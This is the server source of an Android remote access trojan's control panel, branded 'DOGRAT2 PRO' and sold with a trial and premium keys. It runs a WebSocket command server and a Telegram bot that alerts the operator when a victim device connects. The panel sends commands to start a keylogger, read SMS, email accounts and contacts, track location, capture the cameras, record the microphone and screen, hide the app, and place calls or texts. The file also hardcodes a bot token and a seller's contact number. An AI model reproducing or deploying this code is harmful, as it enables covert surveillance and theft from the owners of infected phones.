const express = require('express');
const http = require('http');
const WebSocket = require('ws');
const telegramBot = require('node-telegram-bot-api');
const crypto = require('crypto');
const path = require('path');

// ============ CONFIG ============
const BOT_TOKEN = '8561869160:AAGsM5ONPTfQi7pxmAlVs2qBqvbYSN5SV_U';
const ADMIN_ID = '7196982625';
const PORT = process.env.PORT || 3000;

// ============ INIT ============
const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });
const bot = new telegramBot(BOT_TOKEN, { polling: true });

app.use(express.json({ limit: '50mb' }));
app.use(express.static('public'));

// ============ STORAGE ============
const devices = new Map();
const onlineDevices = new Map();
const premiumUsers = new Map();
const freeTrialEnd = new Date('2026-05-22');

// ============ PREMIUM KEYS (MD5 Hash) ============
const premiumKeys = new Map();
premiumKeys.set('5d41402abc4b2a76b9719d911017c592', { plan: 'premium', duration: 365 }); // "hello"
premiumKeys.set('7d793037a0760186574b0282f2f435e7', { plan: 'premium', duration: 30 }); // "world"

// ============ TELEGRAM BOT ============
bot.onText(/\/start/, (msg) => {
    const chatId = msg.chat.id;
    bot.sendMessage(chatId, 
        `🔥 *DOGRAT2 PRO Panel*\n\n` +
        `✅ Panel is active\n` +
        `📱 Connected devices: ${devices.size}\n` +
        `🟢 Online: ${onlineDevices.size}`,
        { parse_mode: "Markdown" }
    );
});

// ============ WEB PANEL UI ============
app.get('/', (req, res) => {
    res.send(`
        <!DOCTYPE html>
        <html lang="en">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>DOGRAT2 PRO - Remote Control Panel</title>
            <style>
                * {
                    margin: 0;
                    padding: 0;
                    box-sizing: border-box;
                }
                
                body {
                    font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
                    background: #0a0a0a;
                    min-height: 100vh;
                    color: #fff;
                    position: relative;
                    overflow-x: hidden;
                }
                
                /* 3D Animation Background */
                .animation-bg {
                    position: fixed;
                    top: 0;
                    left: 0;
                    width: 100%;
                    height: 100%;
                    z-index: -1;
                    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                    overflow: hidden;
                }
                
                .animation-bg::before {
                    content: '';
                    position: absolute;
                    width: 200%;
                    height: 200%;
                    background: repeating-linear-gradient(
                        transparent,
                        transparent 50px,
                        rgba(255, 255, 255, 0.1) 50px,
                        rgba(255, 255, 255, 0.1) 100px
                    );
                    animation: moveBg 20s linear infinite;
                    transform: rotate(45deg);
                }
                
                @keyframes moveBg {
                    0% { transform: rotate(45deg) translate(-10%, -10%); }
                    100% { transform: rotate(45deg) translate(10%, 10%); }
                }
                
                .container {
                    max-width: 1400px;
                    margin: 0 auto;
                    padding: 20px;
                    position: relative;
                    z-index: 1;
                }
                
                /* Header */
                .header {
                    background: rgba(0, 0, 0, 0.5);
                    backdrop-filter: blur(10px);
                    border-radius: 20px;
                    padding: 20px 30px;
                    margin-bottom: 30px;
                    display: flex;
                    justify-content: space-between;
                    align-items: center;
                    flex-wrap: wrap;
                    gap: 15px;
                    border: 1px solid rgba(255,255,255,0.1);
                }
                
                .logo h1 {
                    font-size: 24px;
                    background: linear-gradient(135deg, #667eea, #764ba2);
                    -webkit-background-clip: text;
                    -webkit-text-fill-color: transparent;
                }
                
                .trial-info {
                    background: rgba(0,0,0,0.5);
                    padding: 10px 20px;
                    border-radius: 15px;
                    text-align: center;
                }
                
                .trial-days {
                    font-size: 12px;
                    color: #ff9800;
                }
                
                .trial-date {
                    font-size: 10px;
                    color: #888;
                }
                
                .theme-toggle {
                    background: rgba(255,255,255,0.1);
                    border: none;
                    color: white;
                    padding: 10px 15px;
                    border-radius: 10px;
                    cursor: pointer;
                }
                
                /* Stats Cards */
                .stats {
                    display: grid;
                    grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
                    gap: 20px;
                    margin-bottom: 30px;
                }
                
                .stat-card {
                    background: rgba(0, 0, 0, 0.5);
                    backdrop-filter: blur(10px);
                    padding: 20px;
                    border-radius: 20px;
                    text-align: center;
                    border: 1px solid rgba(255,255,255,0.1);
                }
                
                .stat-card h3 {
                    font-size: 12px;
                    color: #888;
                    margin-bottom: 10px;
                }
                
                .stat-card .value {
                    font-size: 32px;
                    font-weight: bold;
                }
                
                /* Devices Grid */
                .devices-grid {
                    display: grid;
                    grid-template-columns: repeat(auto-fill, minmax(350px, 1fr));
                    gap: 20px;
                    margin-bottom: 30px;
                }
                
                .device-card {
                    background: rgba(0, 0, 0, 0.5);
                    backdrop-filter: blur(10px);
                    border-radius: 20px;
                    padding: 20px;
                    border: 1px solid rgba(255,255,255,0.1);
                    transition: transform 0.3s;
                }
                
                .device-card:hover {
                    transform: translateY(-5px);
                }
                
                .device-header {
                    display: flex;
                    justify-content: space-between;
                    align-items: center;
                    margin-bottom: 15px;
                }
                
                .device-name {
                    font-size: 18px;
                    font-weight: bold;
                }
                
                .device-status {
                    padding: 5px 10px;
                    border-radius: 20px;
                    font-size: 10px;
                }
                
                .status-online {
                    background: #4caf50;
                    color: white;
                }
                
                .status-offline {
                    background: #f44336;
                    color: white;
                }
                
                .device-info {
                    font-size: 12px;
                    color: #aaa;
                    margin-bottom: 15px;
                }
                
                .device-info p {
                    margin: 5px 0;
                }
                
                .control-btn {
                    width: 100%;
                    background: linear-gradient(135deg, #667eea, #764ba2);
                    border: none;
                    color: white;
                    padding: 12px;
                    border-radius: 10px;
                    cursor: pointer;
                    font-weight: bold;
                    transition: opacity 0.3s;
                }
                
                .control-btn:hover {
                    opacity: 0.8;
                }
                
                /* Control Panel (Hidden by default) */
                .control-panel {
                    background: rgba(0, 0, 0, 0.5);
                    backdrop-filter: blur(10px);
                    border-radius: 20px;
                    padding: 20px;
                    margin-top: 20px;
                    border: 1px solid rgba(255,255,255,0.1);
                    display: none;
                }
                
                .control-panel.active {
                    display: block;
                }
                
                .control-header {
                    display: flex;
                    justify-content: space-between;
                    align-items: center;
                    margin-bottom: 20px;
                    padding-bottom: 15px;
                    border-bottom: 1px solid rgba(255,255,255,0.1);
                }
                
                .back-btn {
                    background: rgba(255,255,255,0.1);
                    border: none;
                    color: white;
                    padding: 10px 20px;
                    border-radius: 10px;
                    cursor: pointer;
                }
                
                .controls-grid {
                    display: grid;
                    grid-template-columns: repeat(auto-fill, minmax(150px, 1fr));
                    gap: 15px;
                }
                
                .control-item {
                    background: rgba(255,255,255,0.05);
                    padding: 15px;
                    border-radius: 15px;
                    text-align: center;
                    cursor: pointer;
                    transition: all 0.3s;
                }
                
                .control-item:hover {
                    background: rgba(255,255,255,0.15);
                    transform: scale(1.05);
                }
                
                .control-item .icon {
                    font-size: 24px;
                    margin-bottom: 8px;
                }
                
                .control-item .label {
                    font-size: 12px;
                }
                
                /* Premium Section */
                .premium-section {
                    background: rgba(255, 152, 0, 0.2);
                    border: 1px solid #ff9800;
                    border-radius: 20px;
                    padding: 20px;
                    margin-top: 30px;
                }
                
                .key-input {
                    display: flex;
                    gap: 10px;
                    margin-top: 15px;
                }
                
                .key-input input {
                    flex: 1;
                    padding: 12px;
                    border-radius: 10px;
                    border: none;
                    background: rgba(255,255,255,0.1);
                    color: white;
                }
                
                .key-input button {
                    background: #ff9800;
                    border: none;
                    padding: 12px 25px;
                    border-radius: 10px;
                    color: white;
                    cursor: pointer;
                }
                
                /* Modal */
                .modal {
                    display: none;
                    position: fixed;
                    top: 0;
                    left: 0;
                    width: 100%;
                    height: 100%;
                    background: rgba(0,0,0,0.8);
                    z-index: 1000;
                    justify-content: center;
                    align-items: center;
                }
                
                .modal-content {
                    background: #1a1a1a;
                    border-radius: 20px;
                    padding: 30px;
                    max-width: 400px;
                    width: 90%;
                    text-align: center;
                }
                
                /* Responsive */
                @media (max-width: 768px) {
                    .controls-grid {
                        grid-template-columns: repeat(auto-fill, minmax(120px, 1fr));
                    }
                }
                
                /* Dark/Light Mode */
                body.light-mode {
                    background: #f5f5f5;
                    color: #333;
                }
                
                body.light-mode .animation-bg {
                    background: linear-gradient(135deg, #e0e0e0, #ccc);
                }
                
                body.light-mode .stat-card,
                body.light-mode .device-card,
                body.light-mode .control-panel {
                    background: rgba(255,255,255,0.9);
                    border-color: rgba(0,0,0,0.1);
                }
            </style>
        </head>
        <body>
            <div class="animation-bg"></div>
            
            <div class="container">
                <div class="header">
                    <div class="logo">
                        <h1>🔥 WELCOME TO TAHIR PANEL</h1>
                    </div>
                    <div class="trial-info">
                        <div class="trial-days" id="trialDays">FREE TRIAL: 15 DAYS LEFT</div>
                        <div class="trial-date">Expires: 22 May 2026</div>
                    </div>
                    <button class="theme-toggle" onclick="toggleTheme()">🌓 Dark/Light</button>
                </div>
                
                <div class="stats">
                    <div class="stat-card">
                        <h3>📱 TOTAL DEVICES</h3>
                        <div class="value" id="totalDevices">0</div>
                    </div>
                    <div class="stat-card">
                        <h3>🟢 ONLINE DEVICES</h3>
                        <div class="value" id="onlineDevices">0</div>
                    </div>
                    <div class="stat-card">
                        <h3>💎 PREMIUM USERS</h3>
                        <div class="value" id="premiumUsers">0</div>
                    </div>
                    <div class="stat-card">
                        <h3>📸 PHOTOS CAPTURED</h3>
                        <div class="value" id="photoCount">0</div>
                    </div>
                </div>
                
                <div id="devicesContainer" class="devices-grid">
                    <!-- Devices will appear here -->
                </div>
                
                <div id="controlPanel" class="control-panel">
                    <div class="control-header">
                        <h3 id="controlDeviceName">Controlling: Device</h3>
                        <button class="back-btn" onclick="closeControlPanel()">← Back to Devices</button>
                    </div>
                    <div class="controls-grid">
                        <div class="control-item" onclick="sendCommand('device_info')">
                            <div class="icon">📱</div>
                            <div class="label">Device Info</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('email_accounts')">
                            <div class="icon">📧</div>
                            <div class="label">Email Accounts</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('notifications')">
                            <div class="icon">🔔</div>
                            <div class="label">Notifications</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('check_sms')">
                            <div class="icon">💬</div>
                            <div class="label">Check SMS</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('torch_on')">
                            <div class="icon">🔦</div>
                            <div class="label">Torch ON</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('torch_off')">
                            <div class="icon">🔦</div>
                            <div class="label">Torch OFF</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('front_camera')">
                            <div class="icon">📸</div>
                            <div class="label">Front Camera</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('back_camera')">
                            <div class="icon">📷</div>
                            <div class="label">Back Camera</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('screenshot')">
                            <div class="icon">📱</div>
                            <div class="label">Screenshot</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('contacts')">
                            <div class="icon">📞</div>
                            <div class="label">Contacts</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('app_list')">
                            <div class="icon">📦</div>
                            <div class="label">App List</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('location')">
                            <div class="icon">📍</div>
                            <div class="label">Location</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('ip_address')">
                            <div class="icon">🌐</div>
                            <div class="label">IP Address</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('set_wallpaper')">
                            <div class="icon">🖼️</div>
                            <div class="label">Set Wallpaper</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('hide_app')">
                            <div class="icon">🙈</div>
                            <div class="label">Hide App</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('show_app')">
                            <div class="icon">👁️</div>
                            <div class="label">Show App</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('volume_up')">
                            <div class="icon">🔊</div>
                            <div class="label">Volume Up</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('volume_down')">
                            <div class="icon">🔉</div>
                            <div class="label">Volume Down</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('mute')">
                            <div class="icon">🔇</div>
                            <div class="label">Mute</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('unmute')">
                            <div class="icon">🔊</div>
                            <div class="label">Unmute</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('lock_device')">
                            <div class="icon">🔒</div>
                            <div class="label">Lock Device</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('unlock_device')">
                            <div class="icon">🔓</div>
                            <div class="label">Unlock Device</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('start_keylogger')">
                            <div class="icon">⌨️</div>
                            <div class="label">Keylogger Start</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('stop_keylogger')">
                            <div class="icon">⌨️</div>
                            <div class="label">Keylogger Stop</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('open_url')">
                            <div class="icon">🌍</div>
                            <div class="label">Open URL</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('play_sound')">
                            <div class="icon">🎵</div>
                            <div class="label">Play Sound</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('stop_sound')">
                            <div class="icon">⏹️</div>
                            <div class="label">Stop Sound</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('make_call')">
                            <div class="icon">📞</div>
                            <div class="label">Make Call</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('send_sms')">
                            <div class="icon">💬</div>
                            <div class="label">Send SMS</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('show_toast')">
                            <div class="icon">💬</div>
                            <div class="label">Show Toast</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('vibrate')">
                            <div class="icon">📳</div>
                            <div class="label">Vibrate</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('screen_record')">
                            <div class="icon">🎥</div>
                            <div class="label">Screen Record</div>
                        </div>
                        <div class="control-item" onclick="sendCommand('mic_record')">
                            <div class="icon">🎙️</div>
                            <div class="label">Mic Record</div>
                        </div>
                    </div>
                    
                    <div class="premium-section" id="premiumSection">
                        <h3>💎 PREMIUM FEATURES</h3>
                        <p>Screen Mirroring • Screen Control • Live Camera Monitor • Block Apps</p>
                        <p>Contact Owner: <strong>+923404923915</strong> (WhatsApp)</p>
                        <div class="key-input">
                            <input type="text" id="premiumKey" placeholder="Enter Premium Key">
                            <button onclick="activatePremium()">Activate</button>
                        </div>
                    </div>
                </div>
            </div>
            
            <div id="modal" class="modal">
                <div class="modal-content">
                    <h3 id="modalTitle">Command Result</h3>
                    <p id="modalMessage"></p>
                    <button onclick="closeModal()" style="margin-top:20px;padding:10px 20px;">OK</button>
                </div>
            </div>
            
            <script>
                let ws = null;
                let currentDeviceId = null;
                let devices = new Map();
                
                // WebSocket Connection
                function connectWebSocket() {
                    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
                    ws = new WebSocket(protocol + '//' + window.location.host);
                    
                    ws.onopen = function() {
                        console.log('WebSocket connected');
                    };
                    
                    ws.onmessage = function(event) {
                        const data = JSON.parse(event.data);
                        handleWebSocketMessage(data);
                    };
                    
                    ws.onclose = function() {
                        setTimeout(connectWebSocket, 3000);
                    };
                }
                
                function handleWebSocketMessage(data) {
                    if (data.type === 'device_list') {
                        updateDevices(data.devices);
                    } else if (data.type === 'command_result') {
                        showModal('Command Result', data.result);
                    }
                }
                
                function updateDevices(deviceList) {
                    devices.clear();
                    const container = document.getElementById('devicesContainer');
                    container.innerHTML = '';
                    
                    deviceList.forEach(device => {
                        devices.set(device.id, device);
                        container.innerHTML += \`
                            <div class="device-card">
                                <div class="device-header">
                                    <span class="device-name">\${device.name}</span>
                                    <span class="device-status \${device.status === 'online' ? 'status-online' : 'status-offline'}">
                                        \${device.status === 'online' ? '🟢 Online' : '🔴 Offline'}
                                    </span>
                                </div>
                                <div class="device-info">
                                    <p>🆔 ID: \${device.id}</p>
                                    <p>📟 Model: \${device.model}</p>
                                    <p>🤖 Android: \${device.android}</p>
                                    <p>🔋 Battery: \${device.battery}%</p>
                                    <p>🏭 Manufacturer: \${device.manufacturer}</p>
                                </div>
                                <button class="control-btn" onclick="controlDevice('\${device.id}', '\${device.name}')">
                                    🎮 Control This Device
                                </button>
                            </div>
                        \`;
                    });
                    
                    document.getElementById('totalDevices').innerHTML = deviceList.length;
                    document.getElementById('onlineDevices').innerHTML = deviceList.filter(d => d.status === 'online').length;
                }
                
                function controlDevice(deviceId, deviceName) {
                    currentDeviceId = deviceId;
                    document.getElementById('controlDeviceName').innerHTML = 'Controlling: ' + deviceName;
                    document.getElementById('controlPanel').classList.add('active');
                    document.getElementById('devicesContainer').style.display = 'none';
                    
                    // Scroll to control panel
                    document.getElementById('controlPanel').scrollIntoView({ behavior: 'smooth' });
                }
                
                function closeControlPanel() {
                    document.getElementById('controlPanel').classList.remove('active');
                    document.getElementById('devicesContainer').style.display = 'grid';
                    currentDeviceId = null;
                }
                
                function sendCommand(command) {
                    if (!currentDeviceId) {
                        showModal('Error', 'No device selected!');
                        return;
                    }
                    
                    if (ws && ws.readyState === WebSocket.OPEN) {
                        ws.send(JSON.stringify({
                            type: 'command',
                            deviceId: currentDeviceId,
                            command: command
                        }));
                        showModal('Command Sent', 'Command "' + command + '" sent to device');
                    } else {
                        showModal('Error', 'WebSocket not connected!');
                    }
                }
                
                function showModal(title, message) {
                    document.getElementById('modalTitle').innerHTML = title;
                    document.getElementById('modalMessage').innerHTML = message;
                    document.getElementById('modal').style.display = 'flex';
                }
                
                function closeModal() {
                    document.getElementById('modal').style.display = 'none';
                }
                
                function toggleTheme() {
                    document.body.classList.toggle('light-mode');
                }
                
                function activatePremium() {
                    const key = document.getElementById('premiumKey').value;
                    if (!key) {
                        showModal('Error', 'Please enter a premium key!');
                        return;
                    }
                    
                    fetch('/api/activate', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ key: key })
                    })
                    .then(res => res.json())
                    .then(data => {
                        if (data.success) {
                            showModal('Success', 'Premium activated! You now have access to all features.');
                        } else {
                            showModal('Error', 'Invalid key! Contact owner: +923404923915');
                        }
                    });
                }
                
                // Calculate trial days
                function updateTrialDays() {
                    const trialEnd = new Date('2026-05-22');
                    const today = new Date();
                    const diffDays = Math.ceil((trialEnd - today) / (1000 * 60 * 60 * 24));
                    const trialElement = document.getElementById('trialDays');
                    if (diffDays > 0) {
                        trialElement.innerHTML = 'FREE TRIAL: ' + diffDays + ' DAYS LEFT';
                        trialElement.style.color = diffDays <= 3 ? '#ff9800' : '#4caf50';
                    } else {
                        trialElement.innerHTML = '⚠️ TRIAL EXPIRED - BUY PREMIUM ⚠️';
                        trialElement.style.color = '#f44336';
                    }
                }
                
                // Initialize
                connectWebSocket();
                updateTrialDays();
                setInterval(updateTrialDays, 3600000); // Update every hour
                
                // Refresh device list every 5 seconds
                setInterval(() => {
                    if (ws && ws.readyState === WebSocket.OPEN) {
                        ws.send(JSON.stringify({ type: 'get_devices' }));
                    }
                }, 5000);
            </script>
        </body>
        </html>
    `);
});

// ============ API ENDPOINTS ============
app.post('/api/activate', (req, res) => {
    const { key } = req.body;
    const md5Key = crypto.createHash('md5').update(key).digest('hex');
    
    if (premiumKeys.has(md5Key)) {
        res.json({ success: true, message: 'Premium activated!' });
    } else {
        res.json({ success: false, message: 'Invalid key!' });
    }
});

// ============ WEB SOCKET HANDLER ============
wss.on('connection', (ws, req) => {
    let deviceId = null;
    
    ws.on('message', (message) => {
        const data = JSON.parse(message);
        
        if (data.type === 'register') {
            deviceId = data.deviceId;
            onlineDevices.set(deviceId, ws);
            
            if (!devices.has(deviceId)) {
                devices.set(deviceId, {
                    id: deviceId,
                    name: data.deviceName,
                    model: data.model,
                    android: data.androidVersion,
                    battery: data.battery,
                    manufacturer: data.manufacturer,
                    status: 'online'
                });
                
                // Send Telegram notification
                bot.sendMessage(ADMIN_ID, 
                    `✅ *NEW DEVICE CONNECTED!*\n\n` +
                    `📱 Name: ${data.deviceName}\n` +
                    `🆔 ID: ${deviceId}\n` +
                    `📟 Model: ${data.model}\n` +
                    `🤖 Android: ${data.androidVersion}\n` +
                    `🔋 Battery: ${data.battery}%\n` +
                    `🏭 Manufacturer: ${data.manufacturer}\n\n` +
                    `🟢 Status: Online\n` +
                    `⏰ Time: ${new Date().toLocaleString()}`,
                    { parse_mode: "Markdown" }
                );
            } else {
                const device = devices.get(deviceId);
                device.status = 'online';
                device.battery = data.battery;
                devices.set(deviceId, device);
            }
            
            // Broadcast device list
            broadcastDeviceList();
        }
        
        else if (data.type === 'command_result') {
            // Send result to web panel
            wss.clients.forEach(client => {
                if (client !== ws && client.readyState === WebSocket.OPEN) {
                    client.send(JSON.stringify({
                        type: 'command_result',
                        result: data.result
                    }));
                }
            });
        }
        
        else if (data.type === 'get_devices') {
            sendDeviceList(ws);
        }
    });
    
    ws.on('close', () => {
        if (deviceId && onlineDevices.has(deviceId)) {
            onlineDevices.delete(deviceId);
            const device = devices.get(deviceId);
            if (device) {
                device.status = 'offline';
                devices.set(deviceId, device);
            }
            broadcastDeviceList();
        }
    });
});

function broadcastDeviceList() {
    const deviceList = Array.from(devices.values()).map(device => ({
        id: device.id,
        name: device.name,
        model: device.model,
        android: device.android,
        battery: device.battery,
        manufacturer: device.manufacturer,
        status: onlineDevices.has(device.id) ? 'online' : 'offline'
    }));
    
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(JSON.stringify({
                type: 'device_list',
                devices: deviceList
            }));
        }
    });
}

function sendDeviceList(ws) {
    const deviceList = Array.from(devices.values()).map(device => ({
        id: device.id,
        name: device.name,
        model: device.model,
        android: device.android,
        battery: device.battery,
        manufacturer: device.manufacturer,
        status: onlineDevices.has(device.id) ? 'online' : 'offline'
    }));
    
    ws.send(JSON.stringify({
        type: 'device_list',
        devices: deviceList
    }));
}

// ============ START SERVER ============
server.listen(PORT, '0.0.0.0', () => {
    console.log('========================================');
    console.log('🔥 DOGRAT2 PRO PANEL STARTED');
    console.log('🚀 Port: ' + PORT);
    console.log('📱 Panel URL: http://localhost:' + PORT);
    console.log('========================================');
});